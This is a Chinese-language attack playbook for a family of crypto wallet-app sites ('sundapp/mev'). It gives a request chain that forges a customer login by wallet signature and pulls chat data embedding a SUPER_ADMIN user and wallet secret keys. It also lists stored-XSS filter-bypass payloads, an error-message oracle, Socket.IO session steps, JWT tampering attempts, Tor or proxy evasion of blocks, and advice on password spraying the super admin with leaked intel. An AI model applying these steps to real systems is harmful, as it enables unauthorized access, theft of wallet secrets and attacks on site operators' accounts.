# sundapp/mev 族：customer JWT → chats/messages 嵌 SUPER_ADMIN

## 触发
- admin SPA title=`mev` + `umi.<hash>.js`，API 在另一 host（如 `api.asdapp.vip`）
- Mining 前台 `c.` / `usdt.` 写死同一 API + `customer-auth/*`
- 本机/直连 API nginx 403，住宅代理或 Tor 才活

## 最短链（一次性脚本）
```python
# challenge -> sign -> login -> chats/messages
POST /api/customer-auth/challenge {"address":"0x...","network":"BSC"}
# message 示例: "Sundapp wallet login\nAddress: 0x...\nNetwork: BSC\nNonce: ...\nIssued At: ..."
# eth_account.messages.encode_defunct + Account.sign_message
POST /api/customer-auth/login {"address","network","signature","message"}
# -> {"user":{...},"jwt":"eyJ...","refreshToken":"eyJ..."}
Authorization: Bearer <jwt>
GET  /api/chats/messages          # 嵌 user=SUPER_ADMIN
POST /api/chats/messages {"message":"..."}
GET  /api/wallets/get-collection-wallet
GET  /api/wallets/get-authorization-wallet  # + secretKey IV:CT
```

## oracle 分档
| 响应 | 含义 |
|---|---|
| `Not authorized, no token` | 端点存在，缺 token |
| `Invalid token type` | 签名通了，但需 admin/`type:user` |
| `invalid signature` | JWT secret 错 |
| `404 Not Found - /api/...` | 路径真不存在 |
| chat `Request contains unsafe content` | HTML/标签型 XSS 被拦；换 `<b>` / `";alert(1)//` / `模板字符串` 可入库 |

## Socket.IO
```
GET /socket.io/?EIO=4&transport=polling
POST ...&sid=SID   body: 40{"token":"<customer_jwt>"}
# 广播 customer_status / unreadUserMessageCountUpdated
```

## 陷阱
- 客户 JWT **提不了权**；alg=none / 改 type 均失败
- 孪生 `admin.sumdapp` / Mining 域 = 同 API，不算新管理权
- 旧案 `0x057edee9...` 类明文钥前缀不能当完整私钥；ENCRYPTION_KEY 强随机，本地 KPA 常 0 hit
- 超管 `twoFAEnabled=true` 时停口令短喷，先用泄露的 email/登录 IP/域名做情报面
